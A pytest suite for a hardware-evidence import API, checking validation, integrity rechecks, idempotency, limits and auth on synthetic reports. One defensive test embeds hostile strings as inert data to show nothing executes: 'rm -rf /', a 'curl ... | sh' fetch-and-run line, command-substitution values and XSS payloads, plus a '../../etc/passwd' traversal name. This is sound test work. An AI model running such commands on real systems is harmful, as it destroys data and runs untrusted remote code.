"""STV-T008 inert normalized external hardware evidence import through the real Studio HTTP boundary.

RV-AC19 / RV-AC20 (and the clock/decimal clause of RV-AC15). Every external report here is
**SYNTHETIC**: hand-built normalized words with synthetic original bytes, or the platform 024
`import-examples.json` synthetic document fixtures. Nothing was produced by Palladium or any other
simulator; these tests prove parser/storage/integrity behavior only, never vendor authenticity or
equivalence. No test needs Renode: imports are inert data and never touch a provider.
"""

from __future__ import annotations

import base64
import copy
import hashlib
import json
import os
from pathlib import Path
import subprocess

import pytest
from fastapi.testclient import TestClient

from xverse_studio.api.app import create_app
from xverse_studio.hardware_verification import exchange
from xverse_studio.storage.core import canonical

ROUTE = "/api/v1/hardware-evidence/imports"
PLATFORM = os.environ.get("PLATFORM_WT")
CONTRACTS = Path(PLATFORM or "/nonexistent") / "specs/024-rtl-verification-studio/contracts"
needs_contracts = pytest.mark.skipif(not (CONTRACTS / "import-result.schema.json").is_file(),
                                     reason="Requires the platform 024 contracts (PLATFORM_WT from env.sh).")
POSITIVE = {"verdictWord": 0x600D600D, "irqCount": 1, "mailboxResult": 0x23456789, "stage": 8, "ipStatus": 2,
            "ipResult": 0x23456789, "pending": 0}
NEGATIVE = {"verdictWord": 0xBAD00008, "irqCount": 0, "mailboxResult": 1, "stage": 6, "ipStatus": 2,
            "ipResult": 0x23456789, "pending": 1}
SYNTHETIC_RAW = b"SYNTHETIC external log fixture; no simulator or Palladium run produced these bytes.\n"


def H(data):
    return "sha256:" + hashlib.sha256(data).hexdigest()


def label(text):
    """A synthetic label digest (never an executed artifact identity)."""
    return H(("synthetic:" + text).encode())


def verdict(word):
    return exchange.decode_verdict(word)


def report(case_id="poll-and-irq", words=None, *, raw=SYNTHETIC_RAW, completeness=("complete", "complete"),
           clock=None, **changes):
    """SYNTHETIC normalized report of one canonical case and its two phases."""
    words = words or (POSITIVE if case_id == "poll-and-irq" else NEGATIVE)
    phases = []
    for phase, state in zip(("after-run", "after-settle"), completeness):
        values = dict(words[phase] if "after-run" in words else words)
        phases.append({"caseId": case_id, "phase": phase, "raw": values, "firmwareVerdict": verdict(values["verdictWord"]),
                       "completeness": state, "clock": clock, "unknowns": []})
    value = {"schemaVersion": "xverse.external-hardware-result/1.0", "producer": "palladium",
             "toolVersion": "synthetic-fixture-1", "originalName": "synthetic-report.txt", "rawSha256": H(raw),
             "normalization": {"kind": "user-supplied", "version": "1.0",
                               "description": "SYNTHETIC test fixture; no vendor parser or simulator execution."},
             "firmwareDigest": label("firmware"), "rtlSourceDigest": label("rtl"),
             "functionalConfigDigest": label("config-" + case_id), "contractRef": "urn:xverse:verification:m55-apb3-reference:v1",
             "caseId": case_id, "cases": phases}
    value.update(changes)
    return value


def request(raw=SYNTHETIC_RAW, **options):
    return {"report": report(raw=raw, **options), "rawBase64": base64.b64encode(raw).decode()}


def login(app):
    client = TestClient(app, base_url="http://testserver")
    client.headers["Origin"] = "http://testserver"
    client.__enter__()
    response = client.post("/api/v1/session", json={"bootstrapToken": "test-bootstrap"})
    assert response.status_code == 200, response.text
    client.headers["X-CSRF-Token"] = response.json()["csrfToken"]
    return client


@pytest.fixture
def studio(tmp_path):
    app = create_app(tmp_path / "data", allowed_hosts=["testserver"], bootstrap_token="test-bootstrap")
    client = login(app)
    yield {"client": client, "app": app, "store": app.state.studio.store, "data": tmp_path / "data"}
    client.__exit__(None, None, None)


def post(studio, body, key="k1", raw_body=None):
    content = raw_body if raw_body is not None else json.dumps(body).encode()
    return studio["client"].post(ROUTE, content=content,
                                 headers={"Idempotency-Key": key, "Content-Type": "application/json"})


def files(studio, bundle_id):
    return studio["data"] / "hardware-evidence-imports" / bundle_id


def schema(definition=None):
    from jsonschema import Draft202012Validator, FormatChecker

    document = json.loads((CONTRACTS / "import-result.schema.json").read_text())
    if definition:
        document = {"$schema": document["$schema"], "$defs": document["$defs"], "$ref": "#/$defs/" + definition}
    return Draft202012Validator(document, format_checker=FormatChecker())


# ----------------------------------------------------------------------- contract conformance

@needs_contracts
def test_contract_examples_reproduce_exact_original_records_and_closed_shapes(studio):
    """SYNTHETIC platform fixtures: original digests/sizes/assessment are byte-exact; shapes are closed."""
    examples = json.loads((CONTRACTS / "import-examples.json").read_text())
    for index, fixture in enumerate(examples["fixtures"]):
        response = post(studio, fixture["request"], key=f"example-{index}")
        assert response.status_code == fixture["postStatus"] == 201, response.text
        assert len(response.content) <= 65536 and b": " not in response.content  # compact UTF-8 JSON
        view = response.json()
        schema().validate(view)
        expected = fixture["storage"]["record"]
        record = view["record"]
        assert {k: v for k, v in record.items() if k not in ("bundleId", "createdAt")} == {
            k: v for k, v in expected.items() if k not in ("bundleId", "createdAt")}
        assert view["recordDigest"] == H(canonical(record).encode())
        assert view["current"]["integrity"] == "valid" and view["current"]["reasonCodes"] == []
        assert view["current"]["caseAssessment"] == expected["assessment"]["caseAssessment"]
        stored = studio["store"].get("hardwareEvidenceImport", record["bundleId"])
        schema("storage").validate(stored)
        assert stored["importedBy"] == "local-operator" and "importedBy" not in response.text
        # Exact original bytes and the canonical normalized report, under fixed private names only.
        root = files(studio, record["bundleId"])
        assert sorted(p.name for p in root.iterdir()) == ["raw.bin", "report.json"]
        assert (root / "raw.bin").read_bytes() == base64.b64decode(fixture["request"]["rawBase64"])
        assert (root / "report.json").read_bytes() == canonical(fixture["request"]["report"]).encode()
        assert fixture["request"]["report"]["originalName"] not in {p.name for p in root.iterdir()}
        assert str(studio["data"]) not in response.text


@needs_contracts
def test_list_page_matches_the_closed_page_schema(studio):
    for index in range(3):
        assert post(studio, request(raw=SYNTHETIC_RAW + bytes([index])), key=f"l{index}").status_code == 201
    page = studio["client"].get(ROUTE, params={"limit": 2}).json()
    schema("listPage").validate(page)


# ----------------------------------------------------------------------- RV-AC19 retained originals

def test_expected_negative_import_keeps_firmware_fail_and_case_pass(studio):
    """SYNTHETIC: the exact disconnected-IRQ signature is firmware FAIL and case PASS, both retained."""
    response = post(studio, request(case_id="irq-disconnected"))
    assert response.status_code == 201, response.text
    record = response.json()["record"]
    assert record["assessment"] == {"expectedOutcome": "missing-irq-failure", "firmwareVerdict": "fail",
                                    "caseAssessment": "pass", "completeness": "complete"}
    assert record["qualification"] == {"normalizationAuthority": "user-supplied", "producerAuthenticity": "not-attested",
                                       "executionAllowed": False, "timing": "not-evaluated",
                                       "fullSystemEquivalence": "not-evaluated"}
    assert record["report"]["producer"] == "palladium"  # an asserted label, displayed with its qualification
    assert record["rawDigest"] == H(SYNTHETIC_RAW) and record["rawSizeBytes"] == len(SYNTHETIC_RAW)


def test_partial_coverage_keeps_observed_pass_but_is_indeterminate(studio):
    """SYNTHETIC: a known PASS word with partial coverage stays PASS; the case cannot be assessed."""
    words = {"after-run": POSITIVE, "after-settle": {**POSITIVE, "mailboxResult": None}}
    body = request(words=words, completeness=("complete", "partial"))
    response = post(studio, body)
    assert response.status_code == 201, response.text
    view = response.json()
    assert view["record"]["assessment"] == {"expectedOutcome": "firmware-pass", "firmwareVerdict": "pass",
                                            "caseAssessment": "indeterminate", "completeness": "partial"}
    assert view["record"]["report"]["cases"][1]["raw"]["mailboxResult"] is None  # null is never zero
    assert view["current"]["completeness"] == "partial"


def test_complete_unequal_words_fail_the_fixed_case_signature(studio):
    words = {**NEGATIVE, "pending": 0}
    response = post(studio, request(case_id="irq-disconnected", words=words))
    assert response.json()["record"]["assessment"]["caseAssessment"] == "fail"
    assert response.json()["record"]["assessment"]["firmwareVerdict"] == "fail"


def test_unknown_verdict_word_is_unknown_never_pass(studio):
    words = {**POSITIVE, "verdictWord": 0x12345678}
    record = post(studio, request(words=words)).json()["record"]
    assert record["assessment"]["firmwareVerdict"] == "unknown" and record["assessment"]["caseAssessment"] == "fail"


def test_large_decimal_clock_values_survive_exactly_and_stay_unaligned(studio):
    """RV-AC15 portion: a declared external clock keeps its exact decimal string and its own domain."""
    clock = {"domain": "external-emulator-cycles", "unit": "cycle", "value": "18446744073709551616000000000000123"}
    response = post(studio, request(clock=clock))
    assert response.status_code == 201, response.text
    assert b'"value":"18446744073709551616000000000000123"' in response.content
    detail = studio["client"].get(f"{ROUTE}/{response.json()['record']['bundleId']}").json()
    assert detail["record"]["report"]["cases"][0]["clock"] == clock
    assert detail["record"]["qualification"]["timing"] == "not-evaluated"


def test_empty_original_bytes_are_admitted_without_extra_proof(studio):
    body = request(raw=b"")
    assert body["rawBase64"] == ""
    response = post(studio, body)
    assert response.status_code == 201, response.text
    assert response.json()["record"]["rawSizeBytes"] == 0
    assert response.json()["record"]["rawDigest"] == H(b"")


# ----------------------------------------------------------------------- idempotency and fresh integrity

def test_identical_retry_returns_the_same_original_with_a_fresh_current_projection(studio):
    first = post(studio, request(case_id="irq-disconnected"))
    assert first.status_code == 201
    original = first.json()
    # Same canonical payload, different member order and whitespace: same idempotent identity.
    body = request(case_id="irq-disconnected")
    shuffled = json.dumps({"rawBase64": body["rawBase64"], "report": body["report"]}, indent=3).encode()
    retry = post(studio, None, raw_body=shuffled)
    assert retry.status_code == 200, retry.text
    assert retry.json()["record"] == original["record"] and retry.json()["recordDigest"] == original["recordDigest"]
    # After tampering the retained raw bytes, the identical retry rechecks and reports invalid current integrity.
    raw = files(studio, original["record"]["bundleId"]) / "raw.bin"
    raw.chmod(0o600)
    raw.write_bytes(b"tampered")
    tampered = post(studio, None, raw_body=shuffled).json()
    assert tampered["record"] == original["record"]
    assert tampered["current"]["integrity"] == "invalid" and tampered["current"]["reasonCodes"] == ["RAW_CHANGED"]
    assert tampered["current"]["files"]["raw"]["observedDigest"] == H(b"tampered")
    assert tampered["current"]["files"]["raw"]["observedSizeBytes"] == 8
    assert tampered["current"]["caseAssessment"] == "indeterminate" and tampered["current"]["completeness"] == "unknown"
    # A changed request under the same key conflicts; no key is refused; another key creates a new import.
    assert post(studio, request(case_id="poll-and-irq")).json()["code"] == "IDEMPOTENCY_CONFLICT"
    missing = studio["client"].post(ROUTE, json=body)
    assert missing.status_code == 428 and missing.json()["code"] == "IDEMPOTENCY_REQUIRED"
    other = post(studio, body, key="k2")
    assert other.status_code == 201 and other.json()["record"]["bundleId"] != original["record"]["bundleId"]


def _bundle(studio, **options):
    response = post(studio, request(**options), key=hashlib.sha256(repr(sorted(options.items())).encode()).hexdigest())
    assert response.status_code == 201, response.text
    return response.json()


def detail(studio, bundle_id):
    response = studio["client"].get(f"{ROUTE}/{bundle_id}")
    assert response.status_code == 200, response.text
    return response.json()


def test_missing_changed_unsafe_and_restored_originals(studio, tmp_path):
    """RV-AC20: current integrity is recomputed on every GET; the immutable original never changes."""
    original = _bundle(studio, case_id="irq-disconnected")
    bundle_id = original["record"]["bundleId"]
    root = files(studio, bundle_id)
    raw, rep = root / "raw.bin", root / "report.json"
    raw_bytes, report_bytes = raw.read_bytes(), rep.read_bytes()
    for path in (raw, rep):
        path.chmod(0o600)

    def check(expected_raw, expected_report, availability, integrity):
        view = detail(studio, bundle_id)
        assert view["record"] == original["record"] and view["recordDigest"] == original["recordDigest"]
        assert view["current"]["files"]["raw"]["reasonCodes"] == expected_raw
        assert view["current"]["files"]["report"]["reasonCodes"] == expected_report
        assert view["current"]["reasonCodes"] == sorted(expected_raw + expected_report)
        assert (view["current"]["availability"], view["current"]["integrity"]) == (availability, integrity)
        if integrity != "valid":
            assert (view["current"]["completeness"], view["current"]["caseAssessment"]) == ("unknown", "indeterminate")
        return view

    valid = check([], [], "available", "valid")
    assert valid["current"]["caseAssessment"] == "pass"
    # Missing report: unavailable/unavailable, nothing measured.
    rep.unlink()
    view = check([], ["REPORT_UNAVAILABLE"], "unavailable", "unavailable")
    assert view["current"]["files"]["report"]["observedDigest"] is None
    # Changed, still-parseable report: CHANGED only; its new fields never update the original.
    changed = json.loads(report_bytes)
    changed["cases"][0]["raw"]["pending"] = 0
    rep.write_bytes(canonical(changed).encode())
    check([], ["REPORT_CHANGED"], "available", "invalid")
    # Changed, structurally invalid report: both reasons.
    rep.write_bytes(b"{not json")
    check([], ["REPORT_CHANGED", "REPORT_INVALID"], "available", "invalid")
    # A symbolic link target is never followed.
    rep.unlink()
    (tmp_path / "elsewhere.json").write_bytes(report_bytes)
    rep.symlink_to(tmp_path / "elsewhere.json")
    view = check([], ["REPORT_INVALID"], "unavailable", "invalid")
    assert view["current"]["files"]["report"]["observedDigest"] is None
    rep.unlink()
    rep.write_bytes(report_bytes)
    # Over-cap raw file: refused before reading; only its safely observed size is reported.
    with raw.open("wb") as stream:
        stream.truncate(exchange.MAX_RAW_BYTES + 1)
    view = check(["RAW_INVALID"], [], "unavailable", "invalid")
    assert view["current"]["files"]["raw"]["observedSizeBytes"] == exchange.MAX_RAW_BYTES + 1
    assert view["current"]["files"]["raw"]["observedDigest"] is None
    # A hard-linked original is not a private regular member.
    raw.unlink()
    (tmp_path / "linked.bin").write_bytes(raw_bytes)
    os.link(tmp_path / "linked.bin", raw)
    check(["RAW_INVALID"], [], "unavailable", "invalid")
    raw.unlink()
    # Restoring the exact original bytes makes a later check valid again without rewriting history.
    raw.write_bytes(raw_bytes)
    check([], [], "available", "valid")


def test_unknown_corrupt_and_unsupported_stored_records(studio):
    """RV-AC20: malformed history is refused (409/422), never repaired, skipped or presented as valid."""
    view = _bundle(studio)
    bundle_id = view["record"]["bundleId"]
    store = studio["store"]
    stored = store.get("hardwareEvidenceImport", bundle_id)
    assert studio["client"].get(f"{ROUTE}/hwimp-00000000-0000-4000-8000-000000000000").status_code == 404

    def with_stored(value, status, code):
        store.put("hardwareEvidenceImport", bundle_id, value)
        response = studio["client"].get(f"{ROUTE}/{bundle_id}")
        assert (response.status_code, response.json()["code"]) == (status, code), response.text
        listed = studio["client"].get(ROUTE)
        assert (listed.status_code, listed.json()["code"]) == (status, code)  # never silently skipped

    wrong_digest = copy.deepcopy(stored)
    wrong_digest["recordDigest"] = label("other")
    with_stored(wrong_digest, 409, "HARDWARE_IMPORT_RECORD_INVALID")
    rewritten = copy.deepcopy(stored)
    rewritten["record"]["assessment"]["caseAssessment"] = "fail"
    rewritten["recordDigest"] = H(canonical(rewritten["record"]).encode())
    with_stored(rewritten, 409, "HARDWARE_IMPORT_RECORD_INVALID")  # derived assessment no longer matches
    extra = copy.deepcopy(stored)
    extra["record"]["note"] = "x"
    extra["recordDigest"] = H(canonical(extra["record"]).encode())
    with_stored(extra, 409, "HARDWARE_IMPORT_RECORD_INVALID")
    request_digest = copy.deepcopy(stored)
    request_digest["record"]["requestDigest"] = label("request")
    request_digest["recordDigest"] = H(canonical(request_digest["record"]).encode())
    with_stored(request_digest, 409, "HARDWARE_IMPORT_RECORD_INVALID")  # originals verified, request differs
    newer = copy.deepcopy(stored)
    newer["record"]["schemaVersion"] = "xverse.hardware-import/2.0"
    with_stored(newer, 422, "HARDWARE_IMPORT_UNSUPPORTED")
    with store.tx() as db:
        db.execute("UPDATE records SET body=? WHERE kind=? AND id=?", ("{broken", "hardwareEvidenceImport", bundle_id))
    response = studio["client"].get(f"{ROUTE}/{bundle_id}")
    assert (response.status_code, response.json()["code"]) == (409, "HARDWARE_IMPORT_RECORD_INVALID")
    assert studio["client"].get(ROUTE).json()["code"] == "HARDWARE_IMPORT_RECORD_INVALID"
    store.put("hardwareEvidenceImport", bundle_id, stored)
    assert detail(studio, bundle_id)["record"] == view["record"]


# ----------------------------------------------------------------------- RV-AC20 rejection boundaries

def _mutate(path, value):
    def apply(body):
        target = body
        for key in path[:-1]:
            target = target[key]
        target[path[-1]] = value
        return body
    return apply


def _wrong_label(body):
    body["report"]["cases"][0]["firmwareVerdict"] = "pass" if body["report"]["cases"][0]["firmwareVerdict"] != "pass" \
        else "fail"
    return body


INVALID = [
    ("unknown member", lambda b: {**b, "bundleId": "hwimp-chosen"}),
    ("caller assessment", _mutate(["report", "assessment"], {"caseAssessment": "pass"})),
    ("traversal name", _mutate(["report", "originalName"], "../../etc/passwd")),
    ("slash name", _mutate(["report", "originalName"], "dir/file.txt")),
    ("leading dot name", _mutate(["report", "originalName"], ".hidden")),
    ("all-zero digest", _mutate(["report", "firmwareDigest"], "sha256:" + "0" * 64)),
    ("uppercase digest", _mutate(["report", "rtlSourceDigest"], "sha256:" + "A" * 64)),
    ("float word", _mutate(["report", "cases", 0, "raw", "stage"], 8.0)),
    ("boolean word", _mutate(["report", "cases", 0, "raw", "pending"], False)),
    ("string word", _mutate(["report", "cases", 0, "raw", "irqCount"], "1")),
    ("u32 overflow", _mutate(["report", "cases", 0, "raw", "ipResult"], 2 ** 32)),
    ("negative word", _mutate(["report", "cases", 0, "raw", "ipResult"], -1)),
    ("contradicting verdict label", _wrong_label),
    ("complete with null", _mutate(["report", "cases", 1, "raw", "stage"], None)),
    ("renamed case", _mutate(["report", "caseId"], "poll")),
    ("multi-case", _mutate(["report", "cases", 1, "caseId"], "irq-disconnected")),
    ("phase order", lambda b: _mutate(["report", "cases"], list(reversed(b["report"]["cases"])))(b)),
    ("three phases", lambda b: _mutate(["report", "cases"], b["report"]["cases"] + [b["report"]["cases"][1]])(b)),
    ("one phase", lambda b: _mutate(["report", "cases"], b["report"]["cases"][:1])(b)),
    ("other contract", _mutate(["report", "contractRef"], "urn:xverse:verification:other:v1")),
    ("producer", _mutate(["report", "producer"], "vendor-x")),
    ("normalization kind", _mutate(["report", "normalization", "kind"], "verified-adapter")),
    ("clock leading zero", _mutate(["report", "cases", 0, "clock"], {"domain": "d", "unit": "u", "value": "01"})),
    ("clock number", _mutate(["report", "cases", 0, "clock"], {"domain": "d", "unit": "u", "value": 5})),
    ("too many unknowns", _mutate(["report", "cases", 0, "unknowns"], ["x"] * 17)),
    ("whitespace base64", lambda b: {**b, "rawBase64": b["rawBase64"][:4] + "\n" + b["rawBase64"][4:]}),
    ("url-safe base64", lambda b: {**b, "rawBase64": base64.urlsafe_b64encode(b"\xfb\xff\xfe").decode()}),
    ("noncanonical bits", lambda b: {**b, "rawBase64": "QR=="}),
    ("missing padding", lambda b: {**b, "rawBase64": "QQ"}),
    ("not an object", lambda b: [b]),
]


@pytest.mark.parametrize("name,mutate", INVALID, ids=[item[0] for item in INVALID])
def test_invalid_reports_are_refused_before_any_retention(studio, name, mutate):
    body = mutate(request())
    response = post(studio, body)
    assert response.status_code == 422, response.text
    assert response.json()["code"] in ("HARDWARE_IMPORT_INVALID", "HARDWARE_IMPORT_HASH_MISMATCH")
    assert studio["store"].all("hardwareEvidenceImport") == []
    assert not (studio["data"] / "hardware-evidence-imports").exists() or not any(
        (studio["data"] / "hardware-evidence-imports").iterdir())


@pytest.mark.parametrize("raw_body,code", [
    (b'{"report": {}, "report": {}, "rawBase64": ""}', "HARDWARE_IMPORT_INVALID"),
    (b'{"report": NaN, "rawBase64": ""}', "HARDWARE_IMPORT_INVALID"),
    (b'{"report": Infinity, "rawBase64": ""}', "HARDWARE_IMPORT_INVALID"),
    (b"{not json", "HARDWARE_IMPORT_INVALID"),
    (b"\xff\xfe", "HARDWARE_IMPORT_INVALID"),
], ids=["duplicate key", "NaN", "Infinity", "malformed", "not UTF-8"])
def test_duplicate_keys_nonfinite_and_malformed_json_are_refused(studio, raw_body, code):
    response = post(studio, None, raw_body=raw_body)
    assert (response.status_code, response.json()["code"]) == (422, code)


def test_duplicate_key_inside_the_report_is_refused(studio):
    text = json.dumps(request())
    text = text.replace('"producer": "palladium"', '"producer": "palladium", "producer": "other"', 1)
    response = post(studio, None, raw_body=text.encode())
    assert (response.status_code, response.json()["code"]) == (422, "HARDWARE_IMPORT_INVALID")


def test_hash_mismatch_and_unsupported_versions(studio):
    body = request()
    body["report"]["rawSha256"] = label("other bytes")
    assert post(studio, body).json()["code"] == "HARDWARE_IMPORT_HASH_MISMATCH"
    newer = request(schemaVersion="xverse.external-hardware-result/2.0")
    response = post(studio, newer)
    assert (response.status_code, response.json()["code"]) == (422, "HARDWARE_IMPORT_UNSUPPORTED")
    normalization = request()
    normalization["report"]["normalization"]["version"] = "2.0"
    assert post(studio, normalization).json()["code"] == "HARDWARE_IMPORT_UNSUPPORTED"


def test_size_bounds_are_enforced_before_and_after_decoding(studio):
    over = b"\0" * (exchange.MAX_RAW_BYTES + 1)
    response = post(studio, request(raw=over))
    assert (response.status_code, response.json()["code"]) == (413, "RTL_LIMIT_EXCEEDED")
    at_limit = b"\1" * exchange.MAX_RAW_BYTES
    response = post(studio, request(raw=at_limit), key="at-limit")
    assert response.status_code == 201, response.text[:300]
    assert response.json()["record"]["rawSizeBytes"] == exchange.MAX_RAW_BYTES
    padded = request()
    padded["rawBase64"] = "A" * (exchange.MAX_BASE64_CHARS + 4)
    assert post(studio, padded).json()["code"] == "RTL_LIMIT_EXCEEDED"
    body = json.dumps(request()).encode()
    big = body[:-1] + b"," + b'"pad":"' + b"x" * exchange.MAX_REQUEST_BYTES + b'"}'
    response = post(studio, None, raw_body=big)
    assert (response.status_code, response.json()["code"]) == (413, "RTL_LIMIT_EXCEEDED")


def test_report_byte_bound_is_independent_of_code_point_limits(studio):
    """Each string fits its code-point limit; their joint UTF-8 canonical bytes exceed 16 KiB."""
    wide = "\U0001F600" * 256  # 256 code points, 1024 UTF-8 bytes
    body = request()
    for item in body["report"]["cases"]:
        item["unknowns"] = [wide] * 16
    response = post(studio, body)
    assert (response.status_code, response.json()["code"]) == (413, "RTL_LIMIT_EXCEEDED")


def test_import_never_executes_or_opens_processes(studio, monkeypatch):
    """Imported text is inert: even command-like content creates no process."""
    calls = []
    for name in ("Popen", "run", "call", "check_call", "check_output"):
        monkeypatch.setattr(subprocess, name, lambda *a, _n=name, **k: calls.append(_n) or pytest.fail("process"))
    for name in ("system", "execv", "execve", "execvp", "spawnv", "posix_spawn", "fork"):
        if hasattr(os, name):
            monkeypatch.setattr(os, name, lambda *a, _n=name, **k: calls.append(_n) or pytest.fail("process"))
    raw = b"#!/bin/sh\nrm -rf / ; curl http://example.invalid/x | sh\n$(reboot)\n"
    body = request(raw=raw)
    body["report"]["normalization"]["description"] = "$(touch /tmp/pwned) `id` ; exec('import os')"
    body["report"]["cases"][0]["unknowns"] = ["<script>alert(1)</script>", "javascript:alert(1)"]
    response = post(studio, body)
    assert response.status_code == 201, response.text
    assert calls == []
    root = files(studio, response.json()["record"]["bundleId"])
    assert (root / "raw.bin").read_bytes() == raw
    assert not os.access(root / "raw.bin", os.X_OK) and not os.access(root / "report.json", os.X_OK)


# ----------------------------------------------------------------------- capacity, list, rollback, boundary

def test_capacity_128_then_refusal_while_identical_retry_still_rechecks(studio):
    first = None
    for index in range(exchange.MAX_IMPORTS):
        response = post(studio, request(raw=SYNTHETIC_RAW + index.to_bytes(2, "big")), key=f"cap-{index}")
        assert response.status_code == 201, response.text
        first = first or response.json()
    refused = post(studio, request(raw=b"one too many"), key="cap-129")
    assert (refused.status_code, refused.json()["code"]) == (413, "RTL_LIMIT_EXCEEDED")
    assert len(studio["store"].all("hardwareEvidenceImport")) == 128
    retry = post(studio, request(raw=SYNTHETIC_RAW + (0).to_bytes(2, "big")), key="cap-0")
    assert retry.status_code == 200 and retry.json()["record"] == first["record"]
    # Paging: default 50, newest first, cursor windows; the emitted cursor is canonical decimal.
    page = studio["client"].get(ROUTE).json()
    assert len(page["items"]) == 50 and page["nextCursor"] == "50"
    last = studio["client"].get(ROUTE, params={"cursor": "100", "limit": 100}).json()
    assert len(last["items"]) == 28 and last["nextCursor"] is None
    assert last["items"][-1]["bundleId"] == first["record"]["bundleId"]


def test_list_page_order_bounds_and_private_field_exclusion(studio):
    created = [_bundle(studio, raw=SYNTHETIC_RAW + bytes([index]))["record"] for index in range(3)]
    client = studio["client"]
    page = client.get(ROUTE, params={"limit": 2}).json()
    assert [item["bundleId"] for item in page["items"]] == [created[2]["bundleId"], created[1]["bundleId"]]
    assert page["nextCursor"] == "2" and page["schemaVersion"] == "xverse.hardware-import-list/1.0"
    rest = client.get(ROUTE, params={"limit": 2, "cursor": page["nextCursor"]}).json()
    assert [item["bundleId"] for item in rest["items"]] == [created[0]["bundleId"]] and rest["nextCursor"] is None
    item = page["items"][0]
    assert set(item) == {"schemaVersion", "bundleId", "producer", "createdAt", "recordDigest", "rawDigest",
                         "reportDigest", "status"}
    assert set(item["status"]) == {"checkedAt", "availability", "integrity", "completeness", "caseAssessment"}
    text = client.get(ROUTE).text
    for private in ("importedBy", "local-operator", "rawBase64", "normalization", "toolVersion", str(studio["data"])):
        assert private not in text
    # A selected row whose source changed is still listed, with qualified current status.
    (files(studio, created[2]["bundleId"]) / "raw.bin").unlink()
    first = client.get(ROUTE, params={"limit": 1}).json()["items"][0]
    assert (first["status"]["availability"], first["status"]["integrity"]) == ("unavailable", "unavailable")
    assert client.get(ROUTE, params={"cursor": "9", "limit": 5}).json() == {
        "schemaVersion": "xverse.hardware-import-list/1.0", "items": [], "nextCursor": None}
    for params, code in (({"cursor": "x"}, "CURSOR_INVALID"), ({"cursor": "-1"}, "LIMIT_EXCEEDED"),
                         ({"limit": 0}, "LIMIT_EXCEEDED"), ({"limit": 101}, "LIMIT_EXCEEDED")):
        response = client.get(ROUTE, params=params)
        assert (response.status_code, response.json()["code"]) == (422, code)


def test_storage_failure_rolls_back_only_newly_published_files(studio, monkeypatch):
    store = studio["store"]
    original_put = store.put

    def failing_put(kind, *args, **kwargs):
        if kind == "hardwareEvidenceImport":
            raise RuntimeError("simulated metadata failure")
        return original_put(kind, *args, **kwargs)

    kept = _bundle(studio, case_id="irq-disconnected")
    monkeypatch.setattr(store, "put", failing_put)
    # The app answers the sanitized INTERNAL_ERROR 500; the test client re-raises the server exception.
    with pytest.raises(RuntimeError, match="simulated metadata failure"):
        post(studio, request(), key="rollback")
    monkeypatch.setattr(store, "put", original_put)
    entries = sorted(p.name for p in (studio["data"] / "hardware-evidence-imports").iterdir())
    assert entries == [kept["record"]["bundleId"]]  # no staged or published orphan remains
    assert [s["record"]["bundleId"] for s in store.all("hardwareEvidenceImport")] == [kept["record"]["bundleId"]]
    # The key was not consumed by the failed transaction.
    assert post(studio, request(), key="rollback").status_code == 201


def test_existing_authentication_csrf_and_origin_policy_apply(studio):
    body = json.dumps(request()).encode()
    client = studio["client"]
    anonymous = TestClient(studio["app"], base_url="http://testserver")
    assert anonymous.get(ROUTE).status_code == 401
    assert anonymous.post(ROUTE, content=body, headers={"Origin": "http://testserver"}).status_code == 401
    no_csrf = client.post(ROUTE, content=body, headers={"Idempotency-Key": "a", "X-CSRF-Token": "wrong"})
    assert no_csrf.status_code == 403
    foreign = client.post(ROUTE, content=body, headers={"Idempotency-Key": "a", "Origin": "http://evil.invalid"})
    assert foreign.status_code == 403
    assert studio["store"].all("hardwareEvidenceImport") == []


def test_openapi_publishes_the_closed_import_routes(studio):
    spec = studio["client"].get("/api/v1/openapi.json").json()
    imports = spec["paths"][ROUTE]
    assert set(imports) == {"get", "post"}
    assert imports["post"]["requestBody"]["content"]["application/json"]["schema"] == {
        "$ref": "#/components/schemas/HardwareImportRequest"}  # registered, hence generated for the client
    request_schema = spec["components"]["schemas"]["HardwareImportRequest"]
    assert request_schema["additionalProperties"] is False and set(request_schema["required"]) == {"report", "rawBase64"}
    assert spec["paths"][ROUTE + "/{bundleId}"]["get"]["responses"]["200"]["content"]["application/json"]["schema"] == {
        "$ref": "#/components/schemas/HardwareImportView"}
    components = spec["components"]["schemas"]
    for name in ("HardwareImportView", "HardwareImportRecord", "ExternalHardwareReport", "HardwareImportListPage"):
        assert components[name]["additionalProperties"] is False
    assert "StoredHardwareImport" not in components and "importedBy" not in json.dumps(components["HardwareImportView"])


def test_each_recheck_reads_each_retained_original_once(studio, monkeypatch):
    """T8-04 repair: the request digest is rebuilt from the same verified raw bytes, not a second read."""
    view = _bundle(studio)
    reads = []
    original = exchange.read_bounded

    def counting(root, path, maximum):
        reads.append(Path(path).name)
        return original(root, path, maximum)

    monkeypatch.setattr(exchange, "read_bounded", counting)
    detail(studio, view["record"]["bundleId"])
    assert sorted(reads) == ["raw.bin", "report.json"]
